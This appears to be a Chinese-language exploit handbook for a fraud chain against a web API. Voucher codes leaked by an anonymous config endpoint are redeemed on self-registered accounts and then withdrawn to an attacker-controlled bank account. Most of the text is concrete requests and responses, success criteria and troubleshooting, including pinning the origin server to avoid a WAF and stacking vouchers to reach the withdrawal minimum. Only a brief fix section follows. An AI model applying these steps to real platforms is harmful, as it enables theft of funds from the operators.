# 匿名券码泄露 → 零成本充值 → 提现复现手册

## 一、前置
- 目标为自研 JSON API（Express 风格 `/api/*`，前端 SPA，鉴权用 `Authorization: Bearer <token>`）。
- 匿名即可读 `/api/config`；无需账号即可先拿到券码。
- 直连目标 HTTPS（`--noproxy '*'`），固定浏览器 UA（curl_cffi chrome131 类），避免前置 WAF 抖掉。

## 二、链路还原（源码/配置面即可看到）
1. `GET /api/config` 返回全站前台配置，`data` 内含：
 - `minWithdraw`（提现门槛，本例 50000）
 - `vouchers`: `[{code, amount, maxClaims, active, claimed}]` —— 明文列出所有奖励券
2. `POST /api/auth/register` 开放自注册，返回 `user.balance`（本例新人礼 10000）与 `token`。
3. `POST /api/verify-code {code, username}` 兑券，返回 `reward` 与 `newBalance`。
4. `POST /api/user/withdraw {amount, bank, accountNumber, accountName}` 发起提现，返回 `newBalance` 与受理文案。
5. 券码校验只看“券存在且 active 且未超 maxClaims”，不校验领取人身份/来源，任何人可兑。

## 三、实测请求/响应（去敏）
```
# 0) 匿名读券码
GET https://TARGET/api/config （无 Cookie / Authorization）
→ 200 {"success":true,"data":{..."minWithdraw":50000,
 "vouchers":[{"code":"AUDIT8535","amount":77777,"maxClaims":5,"active":true,"claimed":2}]}}

# 1) 自注册
POST https://TARGET/api/auth/register
{"username":"zx<rand>","phone":"0812....","password":"Test123456","bank":"BCA","accountNumber":"<自控>","accountName":"zx<rand>"}
→ 200 {"success":true,"user":{"id":"W88-...","balance":10000,"token":"<tok>"}}

# 2) 用券加余额
POST https://TARGET/api/verify-code Authorization: Bearer <tok>
{"code":"AUDIT8535","username":"zx<rand>"}
→ 200 {"success":true,"reward":77777,"newBalance":94777}

# 3) 提现
POST https://TARGET/api/user/withdraw Authorization: Bearer <tok>
{"amount":50000,"bank":"BCA","accountNumber":"<自控>","accountName":"zx<rand>"}
→ 200 {"success":true,"message":"... Rp 50.000 ... berhasil diajukan.","newBalance":44777}
```

## 四、判据
- 命中：匿名 `GET /api/config` 的 `data.vouchers` 中 `active:true` 且 `claimed < maxClaims` 的 `code` 可直接兑。
- 加余额成立：`verify-code` 返回 `success:true` 且 `newBalance = 旧余额 + amount`。
- 提现成立：`withdraw` 返回 `success:true` 且余额按 amount 扣减。
- 真正到账：需再查提现状态接口 / 后台流水 / 对账回调，确认落地；接口 200 不等于到账。

## 五、失败与常见原因
- `/api/config` 回 HTML：命中的是 CDN 缓存外壳或路由错误 → 换路径、`--resolve` 钉源站。
- `verify-code` 报券失效/已用尽：换 `claimed<maxClaims` 的另一条，或等 `maxClaims` 重置。
- `withdraw` 报低于门槛：叠加多券 + 新人奖励凑额。
- `withdraw` 成功但无到账：该站提现为“状态翻转模拟”实现（后台不真实打款），需查对账/回调/后台确认，勿把接口成功误判为资金到账。

## 六、修复建议
- `/api/config` 只应返回券码的展示态摘要，不返回可用 `code` 明文；券码走服务端签发+一次性校验，绑定用户与次数；券码接口加鉴权与防枚举。
